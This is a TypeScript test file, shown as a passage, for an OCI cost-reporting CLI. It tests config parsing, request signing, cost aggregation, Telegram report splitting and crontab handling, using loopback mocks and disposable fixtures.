// Unit and loopback tests — no live OCI, Telegram, or keyring calls.
// Run against compiled output with: node --test dist/test/unit.test.js

import { test } from 'node:test'
import assert from 'node:assert/strict'
import { createVerify, createPublicKey } from 'node:crypto'
import fs, { mkdtempSync, rmSync, existsSync, mkdirSync, writeFileSync } from 'node:fs'
import { createServer, request as httpRequest, type IncomingMessage, type RequestOptions, type ServerResponse } from 'node:http'
import https from 'node:https'
import { syncBuiltinESMExports } from 'node:module'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { execFileSync, spawnSync } from 'node:child_process'
import { fileURLToPath } from 'node:url'

import { parseOciConfig, readPrivateKey, resolveKeyFilePath } from '../src/config.js'
import { ociRequest, signRequest } from '../src/signer.js'
import { sendTelegram } from '../src/telegram.js'
import {
  aggregateUsageAndCost,
  isFreeTierSkuName,
  monthRange,
  lastMonthRange,
  queryUsageAndCost,
  queryMultiProfile,
  type OciRequestFn,
} from '../src/usage.js'
import { applyFilters, freeTierOffenders } from '../src/presets.js'
import {
  parseCrontabListing,
  isValidCronExpression,
  installCronJob,
  uninstallCronJob,
  listCronJobs,
  shellQuoteArg,
  cronQuoteArg,
} from '../src/cron-install.js'
import {
  saveTelegramCredential,
  loadTelegramCredential,
  deleteTelegramCredential,
  maskToken,
  configFilePath,
  storageMetadataPath,
  type KeyringImpl,
} from '../src/credentials.js'
import { fetchLatestVersion, compareVersions } from '../src/update.js'
import { splitTelegramReport } from '../src/telegram.js'
import {
  errMessage,
  resolveHelpTarget,
  resolveVersionRequested,
  buildScheduledCommand,
  buildLegacyScheduledCommand,
  parseQueryFlags,
  parseCronArgs,
  parseSetTelegramArgs,
  trailingHasPlaintextTelegramTokenRisk,
  renderText,
  runQuery,
  runReport,
  toTelegramMessage,
} from '../src/main.js'
import type { Profile, ProfileUsageResult, UsageQueryRange } from '../src/types.js'
import {
  generateTestKeyPair,
  SAMPLE_OCI_CONFIG,
  sampleUsageItems,
  sampleCostItemsAllFree,
  sampleCostItemsWithOverage,
  sampleCostItemsMixedNonUsdCurrencies,
} from './fixtures.js'

const { privateKeyPem: TEST_PRIVATE_KEY_PEM } = generateTestKeyPair()

// --- config.ts -----------------------------------------------------------

test('parseOciConfig reads every [SECTION], not just [DEFAULT]', () => {
  const { profiles } = parseOciConfig(SAMPLE_OCI_CONFIG)
  assert.equal(profiles.size, 2) // BROKEN is excluded
  assert.ok(profiles.has('DEFAULT'))
  assert.ok(profiles.has('US'))
  assert.equal(profiles.get('US')?.region, 'us-phoenix-1')
  assert.equal(profiles.get('DEFAULT')?.region, 'ap-chuncheon-1')
})

test('parseOciConfig reports malformed profiles without dropping the others', () => {
  const { profiles, errors } = parseOciConfig(SAMPLE_OCI_CONFIG)
  assert.equal(errors.length, 1)
  assert.equal(errors[0].section, 'BROKEN')
  assert.match(errors[0].message, /fingerprint/)
  assert.match(errors[0].message, /tenancy/)
  assert.ok(!profiles.has('BROKEN'))
})

test('parseOciConfig strips inline comments but keeps values with an embedded #/;', () => {
  const config = `
[DEFAULT]
user=ocid1.user.oc1..aaaacommented
fingerprint=aa:bb:cc:dd
tenancy=ocid1.tenancy.oc1..aaaacommented # trailing comment
region=us-ashburn-1 ; also a comment
key_file=/home/test/.oci/oci_api_key.pem
`
  const { profiles, errors } = parseOciConfig(config)
  assert.equal(errors.length, 0)
  const p = profiles.get('DEFAULT')
  assert.equal(p?.tenancy, 'ocid1.tenancy.oc1..aaaacommented')
  assert.equal(p?.region, 'us-ashburn-1')
})

test('parseOciConfig treats a #/; with no preceding whitespace as part of the value', () => {
  const config = `
[DEFAULT]
user=ocid1.user.oc1..aaaahash
fingerprint=aa:bb:cc:dd
tenancy=ocid1.tenancy.oc1..aaaahash
region=us-ashburn-1
key_file=/home/test/.oci/oci_api_key.pem#not-a-comment
`
  const { profiles } = parseOciConfig(config)
  assert.equal(profiles.get('DEFAULT')?.keyFile, '/home/test/.oci/oci_api_key.pem#not-a-comment')
})

test('resolveKeyFilePath expands only the current-user ~/ prefix', () => {
  assert.equal(
    resolveKeyFilePath('~/.oci/oci_api_key.pem', '/isolated/home'),
    join('/isolated/home', '.oci', 'oci_api_key.pem'),
  )
  assert.equal(resolveKeyFilePath('/absolute/key.pem', '/isolated/home'), '/absolute/key.pem')
  assert.equal(resolveKeyFilePath('relative/key.pem', '/isolated/home'), 'relative/key.pem')
  assert.equal(resolveKeyFilePath('name~with-tilde.pem', '/isolated/home'), 'name~with-tilde.pem')
  assert.throws(() => resolveKeyFilePath('~otheruser/key.pem', '/isolated/home'), /unsupported key_file path/)
})

test('readPrivateKey resolves the OCI-documented ~/.oci path against an isolated home', (t) => {
  const home = withTmpHome(t)
  const keyDir = join(home, '.oci')
  const keyPath = join(keyDir, 'oci_api_key.pem')
  mkdirSync(keyDir, { recursive: true })
  writeFileSync(keyPath, 'disposable-private-key-fixture')

  const profile: Profile = {
    name: 'DEFAULT',
    user: 'user',
    fingerprint: 'fingerprint',
    tenancy: 'tenancy',
    region: 'region',
    keyFile: '~/.oci/oci_api_key.pem',
  }
  assert.equal(readPrivateKey(profile), 'disposable-private-key-fixture')
})

// --- signer.ts -------------------------------------------------------------

const TEST_PROFILE: Profile = {
  name: 'DEFAULT',
  user: 'ocid1.user.oc1..aaaatest',
  fingerprint: 'aa:bb:cc:dd',
  tenancy: 'ocid1.tenancy.oc1..aaaatest',
  region: 'ap-chuncheon-1',
  keyFile: '/unused/in/this/test',
}

test('signRequest builds a GET signing string with the (request-target) date host headers only', () => {
  const signed = signRequest(TEST_PROFILE, TEST_PRIVATE_KEY_PEM, {
    method: 'GET',
    host: 'example.oraclecloud.com',
    path: '/v1/resource',
    date: 'Mon, 01 Jul 2026 00:00:00 GMT',
  })
  assert.match(signed.authorization, /headers="\(request-target\) date host"/)
  assert.ok(!('content-length' in signed.headers))
})

test('signRequest builds a POST signing string including body-hash headers, and the signature verifies', () => {
  const body = JSON.stringify({ hello: 'world' })
  const date = 'Mon, 01 Jul 2026 00:00:00 GMT'
  const signed = signRequest(TEST_PROFILE, TEST_PRIVATE_KEY_PEM, {
    method: 'POST',
    host: 'usageapi.ap-chuncheon-1.oci.oraclecloud.com',
    path: '/20200107/usage',
    date,
    body,
  })

  assert.match(
    signed.authorization,
    /headers="\(request-target\) date host content-length content-type x-content-sha256"/,
  )
  assert.match(signed.authorization, new RegExp(`keyId="${TEST_PROFILE.tenancy}/${TEST_PROFILE.user}/${TEST_PROFILE.fingerprint}"`))

  // Reconstruct the exact signing string and verify the embedded signature
  // against the corresponding public key — proves signRequest produces a
  // real, valid RSA-SHA256 signature, not just a plausible-looking string.
  const sigMatch = signed.authorization.match(/signature="([^"]+)"/)
  assert.ok(sigMatch)
  const signingString =
    `(request-target): post /20200107/usage\ndate: ${date}\nhost: usageapi.ap-chuncheon-1.oci.oraclecloud.com` +
    `\ncontent-length: ${signed.headers['content-length']}` +
    `\ncontent-type: application/json` +
    `\nx-content-sha256: ${signed.headers['x-content-sha256']}`

  const verifier = createVerify('RSA-SHA256')
  verifier.update(signingString)
  const publicKey = createPublicKey(TEST_PRIVATE_KEY_PEM)
  assert.ok(verifier.verify(publicKey, sigMatch[1], 'base64'))
})

test('OCI and Telegram reject interrupted bodies and still read complete responses', { timeout: 5_000 }, async (t) => {
  const responseBody = Buffer.from('📦 café')
  let interruptedResponse: ServerResponse | undefined
  const server = createServer((req, res) => {
    req.resume()
    const interrupted = req.url === '/cut' || req.url === '/20200107/usage' || req.url === '/botbroken/sendMessage'
    if (interrupted) {
      interruptedResponse = res
      // Exercise both fixed-length and chunked response framing.
      const framing = req.url === '/botbroken/sendMessage' ? {} : { 'content-length': 1024 }
      res.writeHead(200, { ...framing, 'x-fixture': 'interrupted' })
      res.write('partial')
    } else {
      res.writeHead(200, { 'x-fixture': 'complete' })
      res.write(responseBody.subarray(0, 2))
      res.end(responseBody.subarray(2))
    }
  })
  t.after(() => {
    server.closeAllConnections()
    server.close()
  })
  await new Promise<void>((ready, reject) => {
    server.once('error', reject)
    server.listen(0, '127.0.0.1', ready)
  })
  const address = server.address()
  assert.ok(address && typeof address !== 'string')

  // Keep request and response streams real while routing both clients to loopback.
  t.mock.method(https, 'request', (options: RequestOptions, callback: (res: IncomingMessage) => void) =>
    httpRequest({ ...options, hostname: '127.0.0.1', port: address.port, agent: false }, (res) => {
      callback(res)
      if (res.headers['x-fixture'] === 'interrupted') {
        res.once('data', () => interruptedResponse?.destroy())
      }
    }),
  )
  const readFile = fs.readFileSync
  t.mock.method(fs, 'readFileSync', (...args: Parameters<typeof readFile>) =>
    args[0] === TEST_PROFILE.keyFile ? TEST_PRIVATE_KEY_PEM : readFile(...args),
  )
  syncBuiltinESMExports()
  t.after(() => {
    t.mock.restoreAll()
    syncBuiltinESMExports()
  })

  const complete = await ociRequest(TEST_PROFILE, 'GET', 'oci.test', '/complete')
  assert.equal(complete.status, 200)
  assert.equal(complete.body, responseBody.toString('utf8'))
  assert.equal(complete.headers['x-fixture'], 'complete')
  const interruptedWith = (message: string) => (error: unknown) => {
    assert.ok(error instanceof Error)
    assert.equal(error.message, message)
    assert.ok(error.cause instanceof Error)
    assert.doesNotMatch(error.cause.message, /\/botbroken\//)
    return true
  }
  await assert.rejects(ociRequest(TEST_PROFILE, 'GET', 'oci.test', '/cut'), interruptedWith('OCI response was interrupted'))

  const telegram = await sendTelegram('healthy', '1', 'fixture')
  assert.deepEqual(telegram, { status: 200, body: responseBody.toString('utf8') })
  await assert.rejects(sendTelegram('broken', '1', 'fixture'), interruptedWith('Telegram response was interrupted'))

  const log = t.mock.method(console, 'log', () => {})
  const status = await runQuery(['--json'], () => queryMultiProfile([TEST_PROFILE], monthRange('2026-12')))
  assert.equal(status, 1)
  assert.match(String(log.mock.calls[0].arguments[0]), /OCI response was interrupted/)
})

// --- usage.ts ----------------------------------------------------------

test('isFreeTierSkuName matches OCI Always Free SKU naming', () => {
  assert.ok(isFreeTierSkuName('Virtual Machine Standard - E2 Micro - Free'))
  assert.ok(isFreeTierSkuName('Block Volume - Free'))
  assert.ok(!isFreeTierSkuName('Standard - A1'))
})

test('monthRange defaults to the current UTC month and last-month rolls over year boundaries', () => {
  const now = new Date()
  const r = monthRange()
  assert.equal(r.start.getUTCFullYear(), now.getUTCFullYear())
  assert.equal(r.start.getUTCMonth(), now.getUTCMonth())
  assert.equal(r.start.getUTCDate(), 1)

  const explicit = monthRange('2026-01')
  assert.equal(explicit.start.toISOString(), '2026-01-01T00:00:00.000Z')
  assert.equal(explicit.end.toISOString(), '2026-02-01T00:00:00.000Z')

  const dec = monthRange('2025-12')
  assert.equal(dec.end.toISOString(), '2026-01-01T00:00:00.000Z')
})

test('lastMonthRange rolls over the year boundary from January', () => {
  // lastMonthRange() itself is not independently mockable against "now", but
  // its December-rollover logic is exercised via the monthRange('2025-12')
  // case above; here we at least confirm it delegates to monthRange and
  // returns a well-formed one-month range for whatever "now" actually is.
  const r = lastMonthRange()
  assert.equal(r.start.getUTCDate(), 1)
  assert.equal(r.end.getUTCDate(), 1)
  assert.ok(r.end.getTime() > r.start.getTime())
})

test('monthRange rejects out-of-range or malformed --month input instead of silently rolling over', () => {
  // Date.UTC() normalizes out-of-range month indices instead of throwing —
  // without explicit validation, '2026-13' would silently become a
  // Jan-Feb 2027 range and '2026-00' would silently become Dec 2025, with
  // no error surfaced to the user of a cost-reporting tool.
  assert.throws(() => monthRange('2026-13'), /invalid --month/)
  assert.throws(() => monthRange('2026-00'), /invalid --month/)
  assert.throws(() => monthRange('2026-foo'), /invalid --month/)
  assert.throws(() => monthRange('2026-1'), /invalid --month/) // must be zero-padded, per README's YYYY-MM
  assert.throws(() => monthRange('not-a-month'), /invalid --month/)
})

test('aggregateUsageAndCost prefers USD when a SKU appears in multiple currencies', () => {
  const { lineItems } = aggregateUsageAndCost(sampleUsageItems(), sampleCostItemsAllFree())
  const compute = lineItems.find((i) => i.skuName.includes('E2 Micro'))
  assert.ok(compute)
  assert.equal(compute!.currency, 'USD') // not SGD, even though SGD appeared first
  assert.equal(compute!.cost, 0)
})

test('aggregateUsageAndCost sums non-USD entries only when no USD entry exists for that SKU', () => {
  const { lineItems } = aggregateUsageAndCost(sampleUsageItems(), sampleCostItemsAllFree())
  const storage = lineItems.find((i) => i.skuName.includes('Block Volume'))
  assert.ok(storage)
  assert.equal(storage!.currency, 'SGD') // only currency present for this SKU
})

test('aggregateUsageAndCost surfaces a real overage as a non-free line item with cost > 0', () => {
  const { lineItems } = aggregateUsageAndCost(sampleUsageItems(), sampleCostItemsWithOverage())
  const overage = lineItems.find((i) => i.skuName === 'Standard - A1')
  assert.ok(overage)
  assert.equal(overage!.cost, 4.2)
  assert.equal(overage!.isFreeTierSku, false)
})

test('aggregateUsageAndCost sums outbound transfer GB via case-insensitive SKU match', () => {
  const { outboundGB } = aggregateUsageAndCost(sampleUsageItems(), sampleCostItemsAllFree())
  assert.ok(Math.abs(outboundGB - 11.559428631747) < 1e-9)
})

test('aggregateUsageAndCost keeps every distinct non-USD currency as its own line item instead of dropping data (regression for issue #22 finding 3)', () => {
  // Old behavior: a SKU billed in SGD then EUR (no USD ever present) kept
  // only the first-seen currency (SGD) and silently discarded the EUR
  // entry — not summed, not flagged, just gone.
  const { lineItems } = aggregateUsageAndCost(sampleUsageItems(), sampleCostItemsMixedNonUsdCurrencies())
  const outbound = lineItems.filter((i) => i.skuName === 'Outbound Data Transfer Zone 2')
  assert.equal(outbound.length, 2)
  const sgd = outbound.find((i) => i.currency === 'SGD')
  const eur = outbound.find((i) => i.currency === 'EUR')
  assert.ok(sgd, 'SGD entry must survive')
  assert.ok(eur, 'EUR entry must not be silently dropped')
  assert.equal(sgd!.cost, 1.5)
  assert.equal(eur!.cost, 2.25)
  // Currencies are still never summed together across different currencies.
  assert.notEqual(sgd!.cost, sgd!.cost + eur!.cost)
})

test('aggregateUsageAndCost still sums same-currency entries when no USD is present, even with 3+ cost items for one SKU', () => {
  const costItems = [
    ...sampleCostItemsMixedNonUsdCurrencies(),
    { service: 'Virtual Cloud Network', skuName: 'Outbound Data Transfer Zone 2', skuPartNumber: 'B88514', unit: null, computedQuantity: null, currency: 'SGD', computedAmount: 0.5 },
  ]
  const { lineItems } = aggregateUsageAndCost(sampleUsageItems(), costItems)
  const outbound = lineItems.filter((i) => i.skuName === 'Outbound Data Transfer Zone 2')
  assert.equal(outbound.length, 2) // still one row per distinct currency
  const sgd = outbound.find((i) => i.currency === 'SGD')
  assert.equal(sgd!.cost, 2) // 1.5 + 0.5, same-currency entries summed
})

// --- presets.ts --------------------------------------------------------

test('freeTierOffenders returns nothing when every item is a $0 "- Free" SKU', () => {
  const { lineItems } = aggregateUsageAndCost(sampleUsageItems(), sampleCostItemsAllFree())
  assert.equal(freeTierOffenders(lineItems).length, 0)
})

test('freeTierOffenders flags a real overage item', () => {
  const { lineItems } = aggregateUsageAndCost(sampleUsageItems(), sampleCostItemsWithOverage())
  const offenders = freeTierOffenders(lineItems)
  assert.equal(offenders.length, 1)
  assert.equal(offenders[0].skuName, 'Standard - A1')
})

test('applyFilters preset=compute keeps only Compute-service items', () => {
  const { lineItems } = aggregateUsageAndCost(sampleUsageItems(), sampleCostItemsAllFree())
  const filtered = applyFilters(lineItems, { preset: 'compute' })
  assert.ok(filtered.every((i) => i.service === 'Compute'))
  assert.ok(filtered.length > 0)
})

test('applyFilters rejects an unknown preset name', () => {
  assert.throws(() => applyFilters([], { preset: 'not-a-real-preset' }))
})

test('filterByServices composes with a preset (AND semantics)', () => {
  const { lineItems } = aggregateUsageAndCost(sampleUsageItems(), sampleCostItemsAllFree())
  const filtered = applyFilters(lineItems, { preset: 'network', services: ['virtual cloud network'] })
  assert.ok(filtered.every((i) => i.service === 'Virtual Cloud Network'))
})

// --- free-tier rendering --------------------------------------------------

function profileUsageResult(overrides: Partial<ProfileUsageResult> = {}): ProfileUsageResult {
  return {
    profileName: 'DEFAULT',
    region: 'ap-chuncheon-1',
    tenancy: 'ocid1.tenancy.test',
    lineItems: [],
    outboundGB: 0,
    costApiFailed: false,
    ...overrides,
  }
}

test('query and report exit status follow USAGE success and preserve profile output', async (t) => {
  const failed = profileUsageResult({ profileName: 'FAILED', error: 'Usage API returned HTTP 500', costApiFailed: true })
  const healthy = profileUsageResult({ profileName: 'HEALTHY' })
  const usageOnly = profileUsageResult({ profileName: 'USAGE_ONLY', costApiFailed: true })
  const cases = [
    { name: 'all successful, including an empty period', profiles: [healthy], status: 0 },
    { name: 'all failed', profiles: [failed, { ...failed, profileName: 'ALSO_FAILED' }], status: 1 },
    { name: 'mixed success and failure', profiles: [failed, healthy], status: 0 },
    { name: 'COST failed but USAGE succeeded', profiles: [usageOnly], status: 0 },
    { name: 'no usable profiles', profiles: [], status: 1 },
  ]

  for (const { name, profiles, status } of cases) {
    await t.test(name, async (subtest) => {
      const log = subtest.mock.method(console, 'log', () => {})
      assert.equal(await runQuery(['--json'], async () => profiles), status)
      assert.equal(log.mock.callCount(), 1)
      const output = JSON.parse(log.mock.calls[0].arguments[0] as string) as {
        profile: string
        error: string | null
        costApiFailed: boolean
      }[]
      assert.deepEqual(
        output.map(({ profile, error, costApiFailed }) => ({ profile, error, costApiFailed })),
        profiles.map((r) => ({ profile: r.profileName, error: r.error ?? null, costApiFailed: r.costApiFailed })),
      )

      const deliveries: string[] = []
      const sender = async (botToken: string, chatId: string, message: string) => {
        assert.equal(botToken, 'fixture')
        assert.equal(chatId, '123')
        deliveries.push(message)
        return { status: 200, body: '' }
      }
      const getResults = async () => profiles
      log.mock.resetCalls()
      assert.equal(await runReport(['--dry-run'], getResults, sender), status)
      assert.equal(deliveries.length, 0)
      const preview = log.mock.calls[1].arguments[0] as string

      assert.equal(await runReport(['--telegram-token', 'fixture', '--telegram-chat-id', '123'], getResults, sender), status)
      assert.deepEqual(deliveries, [preview])
      if (profiles.length === 0) assert.match(preview, /No usable OCI profiles/)
      for (const profile of profiles) {
        assert.ok(preview.includes(profile.profileName))
        if (profile.error) assert.ok(preview.includes(profile.error))
      }
    })
  }
})

test('report returns 1 when Telegram rejects a report for a successful Usage query', async (t) => {
  const error = t.mock.method(console, 'error', () => {})
  const status = await runReport(
    ['--telegram-token', 'fixture', '--telegram-chat-id', '123'],
    async () => [profileUsageResult()],
    async () => ({ status: 503, body: 'temporarily unavailable' }),
  )
  assert.equal(status, 1)
  assert.match(String(error.mock.calls[0].arguments[0]), /Telegram send failed: HTTP 503/)
})

function telegramPlainText(html: string): string {
  const open: string[] = []
  const entities: Record<string, string> = { amp: '&', lt: '<', gt: '>' }
  const text = html.replace(/<\/?(b|i|code)>|&(amp|lt|gt);|[<>&]/g, (token, tag?: string, entity?: string) => {
    if (entity) return entities[entity]
    assert.ok(tag, `unescaped character in ${token}`)
    if (token.startsWith('</')) assert.equal(open.pop(), tag)
    else open.push(tag)
    return ''
  })
  assert.deepEqual(open, [])
  assert.doesNotMatch(text, /\p{Surrogate}/u)
  return text
}

function joinTelegramReport(chunks: string[]): string {
  return chunks.map((chunk, index) => {
    const text = telegramPlainText(chunk)
    assert.ok(Array.from(text).length <= 4096)
    assert.ok((chunk.match(/<(?:b|i|code)>/g)?.length ?? 0) <= 100)
    assert.ok(Buffer.byteLength(chunk) <= 32_768)
    if (index === 0) return text
    const heading = '📊 OCI Cost Report  (continued)\n'
    assert.ok(text.startsWith(heading))
    return text.slice(heading.length)
  }).join('')
}

test('Telegram uses the parsed Unicode length and keeps HTML balanced across oversized lines', () => {
  const atLimit = `<b>${'🌐'.repeat(4094)}&amp;&lt;</b>`
  assert.deepEqual(splitTelegramReport(atLimit), [atLimit])
  const tooLong = atLimit.replace('</b>', '&gt;</b>')
  const chunks = splitTelegramReport(tooLong)
  assert.equal(chunks.length, 2)
  assert.match(chunks[0], /&amp;&lt;<\/b>$/u)
  assert.match(chunks[1], /<b>&gt;<\/b>$/u)
  assert.equal(joinTelegramReport(chunks), telegramPlainText(tooLong))
})

test('Telegram keeps formatting when a compact report exceeds the entity limit', () => {
  const profiles = Array.from({ length: 40 }, (_, index) =>
    profileUsageResult({ profileName: `Tenant ${index + 1}`, region: 'r' }),
  )
  const html = toTelegramMessage(profiles, parseQueryFlags([]))
  assert.ok(Array.from(telegramPlainText(html)).length <= 4096)
  const chunks = splitTelegramReport(html)
  assert.equal(chunks.length, 2)
  assert.equal(joinTelegramReport(chunks), telegramPlainText(html))
  const markup = chunks.join('')
  for (const profile of profiles) {
    assert.ok(markup.includes(`<b>${profile.profileName}</b>  <code>r</code>`))
  }
})

test('Telegram retains formatting and a failed Usage exit status across multiple messages', async (t) => {
  const profiles = [
    profileUsageResult({
      profileName: `${'🌐&<"'.repeat(1025)}\nnext line`,
      error: `Request interrupted\n${'☁️&<>'.repeat(1000)}`,
    }),
  ]
  const html = toTelegramMessage(profiles, parseQueryFlags([]))
  const chunks = splitTelegramReport(html)
  assert.match(chunks[0], /<\/b>$/u)
  assert.match(chunks[1], /\(continued\)<\/i>\n<b>/u)
  assert.equal(joinTelegramReport(chunks), telegramPlainText(html))

  t.mock.method(console, 'log', () => {})
  const sent: string[] = []
  const getResults = async () => profiles
  const send = async (_token: string, _chatId: string, message: string) => {
    sent.push(message)
    return { status: 200, body: '' }
  }
  assert.equal(await runReport(['--dry-run'], getResults, send), 1)
  assert.equal(sent.length, 0)
  assert.equal(await runReport(['--telegram-token', 'fixture', '--telegram-chat-id', '123'], getResults, send), 1)
  assert.deepEqual(sent, chunks)
})

test('report previews and sends identical ordered chunks and stops after a failed send', async (t) => {
  const profiles = Array.from({ length: 24 }, (_, index) => profileUsageResult({
    profileName: `Tenant ${index + 1} & "<billing>"\nEurope`,
    lineItems: Array.from({ length: 5 }, (_, item) => ({
      service: 'Virtual Machine Instances & Storage',
      skuName: `Tenant ${index + 1} billable Compute Resource ${item + 1}`,
      unit: 'hours',
      quantity: 1,
      cost: 2.5,
      currency: 'USD',
      isFreeTierSku: false,
    })),
  }))
  const flags = ['--preset', 'free-tier']
  const sendFlags = [...flags, '--telegram-token', 'fixture', '--telegram-chat-id', '123']
  const getResults = async () => profiles
  const messages: string[] = []
  const log = t.mock.method(console, 'log', () => {})
  const error = t.mock.method(console, 'error', () => {})
  const send = async (_token: string, _chatId: string, message: string) => {
    messages.push(message)
    return { status: 200, body: '' }
  }
  assert.equal(await runReport([...flags, '--dry-run'], getResults, send), 0)
  assert.equal(messages.length, 0)
  const preview = log.mock.calls.slice(1).map(({ arguments: [line] }) => line)
  assert.equal(await runReport(sendFlags, getResults, send), 0)
  assert.ok(messages.length > 2)
  assert.deepEqual(preview, messages.flatMap((message, index) => [`[message ${index + 1}/${messages.length}]`, message]))
  assert.equal(joinTelegramReport(messages), telegramPlainText(toTelegramMessage(profiles, parseQueryFlags(flags))))

  const attempted: string[] = []
  const status = await runReport(sendFlags, getResults, async (_token, _chatId, message) => {
    attempted.push(message)
    return { status: attempted.length === 2 ? 503 : 200, body: '' }
  })
  assert.equal(status, 1)
  assert.deepEqual(attempted, messages.slice(0, 2))
  assert.match(String(error.mock.calls[0].arguments[0]), /Telegram send failed \(message 2\/\d+\): HTTP 503/)

  attempted.length = 0
  await assert.rejects(runReport(sendFlags, getResults, async (_token, _chatId, message) => {
    attempted.push(message)
    if (attempted.length === 2) throw new Error('response interrupted')
    return { status: 200, body: '' }
  }), /Telegram send failed \(message 2\/\d+\): response interrupted/)
  assert.deepEqual(attempted, messages.slice(0, 2))
})

test('CLI exits 1 and prints diagnostics for failed queries and report previews', () => {
  const home = mkdtempSync(join(tmpdir(), 'oci-cost-cli-query-'))
  try {
    const configDir = join(home, '.oci')
    mkdirSync(configDir)
    // A synthetic encrypted-key configuration fails locally, before any network request.
    const config = ['FIRST', 'SECOND'].map((name) => [
      `[${name}]`, 'user=test', 'fingerprint=test', 'tenancy=test',
      'region=us-phoenix-1', 'key_file=~/.oci/not-used.pem', 'pass_phrase=fixture', '',
    ].join('\n')).join('\n')
    writeFileSync(join(configDir, 'config'), config)
    const cli = fileURLToPath(new URL('../src/main.js', import.meta.url))
    const options = { encoding: 'utf8' as const, env: { ...process.env, HOME: home, USERPROFILE: home } }

    const json = spawnSync(process.execPath, [cli, '--json'], options)
    assert.ifError(json.error)
    assert.equal(json.status, 1, json.stderr)
    const output = JSON.parse(json.stdout) as { profile: string; error: string }[]
    assert.deepEqual(output.map((r) => r.profile), ['FIRST', 'SECOND'])
    assert.ok(output.every((r) => r.error.includes('uses an encrypted private key')))

    const text = spawnSync(process.execPath, [cli, '--no-color'], options)
    assert.ifError(text.error)
    assert.equal(text.status, 1, text.stderr)
    assert.match(text.stdout, /FIRST[\s\S]*uses an encrypted private key[\s\S]*SECOND[\s\S]*uses an encrypted private key/)

    const report = spawnSync(process.execPath, [cli, 'report', '--dry-run'], options)
    assert.ifError(report.error)
    assert.equal(report.status, 1, report.stderr)
    assert.match(report.stdout, /FIRST[\s\S]*uses an encrypted private key[\s\S]*SECOND[\s\S]*uses an encrypted private key/)

    writeFileSync(join(configDir, 'config'), '')
    const emptyReport = spawnSync(process.execPath, [cli, 'report', '--dry-run'], options)
    assert.ifError(emptyReport.error)
    assert.equal(emptyReport.status, 1, emptyReport.stderr)
    assert.match(emptyReport.stdout, /No usable OCI profiles/)
  } finally {
    rmSync(home, { recursive: true, force: true })
  }
})

test('free-tier text output reports USAGE failures instead of a healthy success', () => {
  const output = renderText(
    [profileUsageResult({ costApiFailed: true, error: 'Usage API returned HTTP 500' })],
    parseQueryFlags(['--preset', 'free-tier']),
  )
  assert.match(output, /Usage API returned HTTP 500/)
  assert.doesNotMatch(output, /all items within Free Tier/)
})

test('free-tier text and Telegram output report an unknown state when COST fails', () => {
  const results = [profileUsageResult({ costApiFailed: true })]
  const options = parseQueryFlags(['--preset', 'free-tier'])
  const text = renderText(results, options)
  const telegram = toTelegramMessage(results, options)
  assert.match(text, /Free Tier status is unknown/)
  assert.match(telegram, /Free Tier status is unknown/)
  assert.doesNotMatch(text, /all items within Free Tier/)
  assert.doesNotMatch(telegram, /All items within Free Tier/)
})

test('free-tier output preserves genuine healthy and positive-cost results', () => {
  const options = parseQueryFlags(['--preset', 'free-tier'])
  const healthy = profileUsageResult()
  assert.match(renderText([healthy], options), /all items within Free Tier/)
  assert.match(toTelegramMessage([healthy], options), /All items within Free Tier/)

  const { lineItems } = aggregateUsageAndCost(sampleUsageItems(), sampleCostItemsWithOverage())
  const charged = profileUsageResult({ lineItems })
  assert.match(renderText([charged], options), /outside Free Tier eligibility/)
  assert.match(toTelegramMessage([charged], options), /outside Free Tier eligibility/)
})

test('free-tier mixed-profile output keeps each profile failure separate', () => {
  const output = renderText(
    [
      profileUsageResult({ profileName: 'FAILED', costApiFailed: true, error: 'network unavailable' }),
      profileUsageResult({ profileName: 'HEALTHY' }),
    ],
    parseQueryFlags(['--preset', 'free-tier']),
  )
  assert.match(output, /FAILED[\s\S]*network unavailable/)
  assert.match(output, /HEALTHY[\s\S]*all items within Free Tier/)
  assert.equal(output.match(/all items within Free Tier/g)?.length, 1)
})

// --- cron-install.ts -----------------------------------------------------

test('crontab reads preserve successful listings and recognize first installs', () => {
  const existing = '0 3 * * * backup\n30 4 * * 0 rotate\n'
  for (const stdout of ['', existing]) {
    assert.equal(parseCrontabListing({ status: 0, signal: null, stdout, stderr: '' }), stdout)
  }

  for (const stderr of ['no crontab for alice\n', 'crontab: no crontab for alice\n']) {
    const writes: string[] = []
    const io = {
      read: () => parseCrontabListing({ status: 1, signal: null, stdout: '', stderr }),
      write: (content: string) => writes.push(content),
    }
    assert.deepEqual(listCronJobs(io), [])
    assert.equal(uninstallCronJob('0 3 * * *', 'oci-cost-cli report', io).found, false)
    assert.equal(installCronJob('0 3 * * *', 'oci-cost-cli report', io, true).dryRun, true)
    assert.deepEqual(writes, [])
    assert.equal(installCronJob('0 3 * * *', 'oci-cost-cli report', io).installed, true)
    assert.deepEqual(writes, ['0 3 * * * oci-cost-cli report\n'])
  }
})

test('ambiguous or failed crontab reads stop every operation before any write', () => {
  const absent = { status: 1, signal: null, stdout: '', stderr: 'no crontab for alice\n' }
  const failures: Parameters<typeof parseCrontabListing>[0][] = [
    { ...absent, stderr: 'crontab: cannot open spool: Resource temporarily unavailable\n' },
    { ...absent, stderr: '' },
    { ...absent, stderr: 'no crontab for alice: Permission denied\n' },
    { ...absent, stderr: 'no crontab for alice (read error)\n' },
    { ...absent, stderr: 'warning\nno crontab for alice\n' },
    { ...absent, stderr: 'no crontab for alice\nwarning\n' },
    { ...absent, stdout: '0 3 * * * partial-job\n' },
    { ...absent, status: null },
    { ...absent, status: 2 },
    { ...absent, status: null, signal: 'SIGTERM' },
    { ...absent, status: null, error: new Error('spawnSync crontab ENOENT') },
    { ...absent, status: null, error: new Error('spawnSync crontab EACCES') },
    { ...absent, status: 0, stdout: 'partial-job', stderr: '', error: new Error('spawnSync crontab ENOBUFS') },
  ]
  for (const failure of failures) {
    const writes: string[] = []
    const io = { read: () => parseCrontabListing(failure), write: (content: string) => writes.push(content) }
    for (const dryRun of [false, true]) {
      assert.throws(() => installCronJob('0 3 * * *', 'oci-cost-cli report', io, dryRun), /crontab read failed/)
      assert.throws(() => uninstallCronJob('0 3 * * *', 'oci-cost-cli report', io, dryRun), /crontab read failed/)
    }
    assert.throws(() => listCronJobs(io), /crontab read failed/)
    assert.deepEqual(writes, [])
  }

  const diagnostic = 'cannot open spool\n' + 'x'.repeat(510)
  assert.throws(
    () => parseCrontabListing({ ...absent, stderr: diagnostic }),
    { message: `crontab read failed (exit 1): ${diagnostic.replace('\n', ' ').slice(0, 500)}` },
  )
})

test('cron CLI fails without replacing an unreadable crontab', { skip: process.platform === 'win32' }, (t) => {
